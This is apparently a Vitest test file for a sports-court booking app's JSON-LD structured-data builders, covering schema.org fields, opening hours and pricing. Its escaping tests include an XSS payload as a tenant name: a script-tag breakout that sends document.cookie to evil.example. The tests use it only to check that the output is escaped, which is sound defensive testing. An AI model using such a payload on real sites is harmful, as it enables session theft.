import { describe, expect, it } from 'vitest'
import {
  buildLocalBusiness,
  buildBreadcrumbList,
  buildWebSite,
  buildOrganization,
  buildSoftwareApplication,
  renderStructuredData,
} from '@/lib/seo/structured-data'
import {
  courtCountListPricesCents,
  MAX_CATALOG_COURTS,
  monthlyListAmount,
} from '@/modules/billing/pricing'
import { TRIAL_DAYS } from '@/shared/constants'
import { existsSync } from 'node:fs'
import path from 'node:path'
import type { PublicTenant } from '@/modules/tenants/public.service'

const FIXTURE_TENANT: PublicTenant = {
  id: 'tid',
  slug: 'complejo-x',
  name: 'Complejo X',
  description: 'Mejor complejo',
  logoUrl: null,
  coverUrl: 'https://cdn.example/cover.jpg',
  address: 'Av. 123',
  city: 'Luján',
  province: 'Buenos Aires',
  phone: '+5491100000000',
  whatsapp: null,
  openingHours: {
    mon: { open: '08:00', close: '23:00' },
    tue: { open: '08:00', close: '23:00' },
    wed: { open: '08:00', close: '23:00' },
    thu: { open: '08:00', close: '23:00' },
    fri: { open: '08:00', close: '00:00' }, // midnight → must map to 23:59
    sat: { open: '08:00', close: '00:00' },
    sun: { open: '08:00', close: '23:00', closed: true }, // closed → filtered
  },
  closedDates: [],
  closesNextDay: false,
  status: 'active',
  marketplaceVisible: true,
  canceledPeriodEnd: null,
  timezone: 'America/Argentina/Buenos_Aires',
  allowOnlineBooking: true,
  requiresDeposit: false,
  depositPercentage: 30,
  hidePrices: false,
  acceptsCash: true,
  acceptsTransfer: true,
  cancellationHoursBefore: 12,
  bookingAdvanceDays: 6,
  bookingMinAdvanceHours: 0,
  amenities: { techado: true, estacionamiento: true },
  latitude: -34.5703,
  longitude: -59.105,
}

describe('buildLocalBusiness', () => {
  it('emits SportsActivityLocation with required fields', () => {
    const node = buildLocalBusiness(FIXTURE_TENANT)
    expect(node['@context']).toBe('https://schema.org')
    expect(node['@type']).toBe('SportsActivityLocation')
    expect(node.name).toBe('Complejo X')
    expect(node.telephone).toBe('+5491100000000')
    expect(node.image).toBe('https://cdn.example/cover.jpg')
  })

  it('emits PostalAddress with addressCountry=AR', () => {
    const node = buildLocalBusiness(FIXTURE_TENANT)
    const addr = node.address as Record<string, unknown>
    expect(addr['@type']).toBe('PostalAddress')
    expect(addr.streetAddress).toBe('Av. 123')
    expect(addr.addressLocality).toBe('Luján')
    expect(addr.addressRegion).toBe('Buenos Aires')
    expect(addr.addressCountry).toBe('AR')
  })

  it('emits openingHoursSpecification array, filters closed days, maps 00:00 close to 23:59', () => {
    const node = buildLocalBusiness(FIXTURE_TENANT)
    const hours = node.openingHoursSpecification as Array<Record<string, unknown>>
    expect(hours).toBeInstanceOf(Array)
    // Sunday is closed → should not appear
    const days = hours.map((h) => h.dayOfWeek)
    expect(days).not.toContain('Sunday')
    expect(days).toContain('Monday')
    expect(days).toContain('Friday')
    // Friday closes at 00:00 → must be mapped to 23:59
    const fri = hours.find((h) => h.dayOfWeek === 'Friday')
    expect(fri).toBeDefined()
    expect(fri!.closes).toBe('23:59')
  })

  it('omits description when null', () => {
    const node = buildLocalBusiness({ ...FIXTURE_TENANT, description: null })
    expect(node.description).toBeUndefined()
  })
})

describe('buildBreadcrumbList', () => {
  it('emits ListItems with sequential positions starting at 1', () => {
    const node = buildBreadcrumbList([
      { name: 'Inicio', url: 'https://x/' },
      { name: 'Explorar', url: 'https://x/explorar' },
      { name: 'Complejo', url: 'https://x/complejo' },
    ])
    expect(node['@type']).toBe('BreadcrumbList')
    const items = node.itemListElement as Array<Record<string, unknown>>
    expect(items).toHaveLength(3)
    expect(items[0]!.position).toBe(1)
    expect(items[1]!.position).toBe(2)
    expect(items[2]!.position).toBe(3)
    expect(items[0]!.name).toBe('Inicio')
  })
})

describe('buildWebSite', () => {
  it('emits SearchAction with urlTemplate and query-input', () => {
    const node = buildWebSite()
    expect(node['@type']).toBe('WebSite')
    const action = node.potentialAction as Record<string, unknown>
    expect(action['@type']).toBe('SearchAction')
    expect(action['query-input']).toBe('required name=search_term_string')
    const target = action.target as Record<string, unknown>
    expect(target.urlTemplate).toContain('{search_term_string}')
  })
})

describe('buildOrganization', () => {
  it('emits Organization with name + url + logo', () => {
    const node = buildOrganization()
    expect(node['@type']).toBe('Organization')
    expect(node.name).toBe('TurnoGol')
    expect(node.url).toBeDefined()
    expect(node.logo).toBeDefined()
  })
})

describe('entidad TurnoGol', () => {
  it('Organization, WebSite y SoftwareApplication son UNA entidad (mismo @id)', () => {
    const org = buildOrganization()
    const site = buildWebSite()
    const app = buildSoftwareApplication()
    expect(org['@id']).toMatch(/\/#org$/)
    expect(site.publisher).toEqual({ '@id': org['@id'] })
    expect(app.publisher).toEqual({ '@id': org['@id'] })
    expect(site.inLanguage).toBe('es-AR')
  })

  it('el logo de la entidad es un archivo que existe en public/', () => {
    const logo = String(buildOrganization().logo)
    const file = new URL(logo).pathname
    expect(existsSync(path.join(process.cwd(), 'public', file))).toBe(true)
  })

  it('no inventa funciones: la descripción no nombra lo que no está en producción', () => {
    const text = `${buildOrganization().description} ${buildSoftwareApplication().description}`
    for (const vetado of ['recordatorio', 'push', 'notificaci', 'torneo', 'gratis para siempre']) {
      expect(text.toLowerCase()).not.toContain(vetado)
    }
  })
})

describe('buildSoftwareApplication', () => {
  it('el rango de precios sale de la lista que cobra el checkout, en pesos', () => {
    const range = buildSoftwareApplication(courtCountListPricesCents()).offers as Record<
      string,
      unknown
    >
    const params = { priceFirstCourtCents: 0, priceExtraCourtCents: 0, byCourtCount: true as const }
    expect(range['@type']).toBe('AggregateOffer')
    expect(range.lowPrice).toBe(String(monthlyListAmount(1, params) / 100))
    expect(range.highPrice).toBe(String(monthlyListAmount(MAX_CATALOG_COURTS, params) / 100))
    expect(range.offerCount).toBe(MAX_CATALOG_COURTS)
    expect(range.priceCurrency).toBe('ARS')
    expect(String(range.name)).toContain(`${TRIAL_DAYS} días de prueba`)
  })

  it('sin precios (páginas que no los muestran) no publica ninguna oferta', () => {
    expect(buildSoftwareApplication().offers).toBeUndefined()
  })

  it('nunca publica una oferta de $0: los buscadores la muestran como "Gratis"', () => {
    const json = JSON.stringify(buildSoftwareApplication(courtCountListPricesCents()))
    expect(json).not.toMatch(/"price":"0"/)
  })

  it('la lista que recibe la web es una copia: tocarla no cambia lo que se cobra', () => {
    const copy = courtCountListPricesCents()
    copy[0] = 1
    const params = { priceFirstCourtCents: 0, priceExtraCourtCents: 0, byCourtCount: true as const }
    expect(monthlyListAmount(1, params)).not.toBe(1)
  })

  it('no declara reseñas que no existen', () => {
    expect(buildSoftwareApplication().aggregateRating).toBeUndefined()
  })
})

describe('renderStructuredData', () => {
  it('escapes a literal </script> in free-text tenant fields so it cannot break out of the JSON-LD <script> tag', () => {
    const node = buildLocalBusiness({
      ...FIXTURE_TENANT,
      name: "Cancha</script><script>fetch('https://evil.example/c?d='+document.cookie)</script>",
    })
    const html = renderStructuredData(node)
    expect(html).not.toContain('</script>')
    expect(html).not.toContain('<script>')
    expect(html).not.toContain('<')
    expect(html).not.toContain('>')
  })

  it('still serializes to valid JSON that round-trips to the original data', () => {
    const node = buildLocalBusiness({
      ...FIXTURE_TENANT,
      name: 'Cancha</script><script>alert(1)</script>',
      address: 'Av. Libertador 1234',
    })
    const html = renderStructuredData(node)
    expect(JSON.parse(html)).toEqual(node)
  })
})
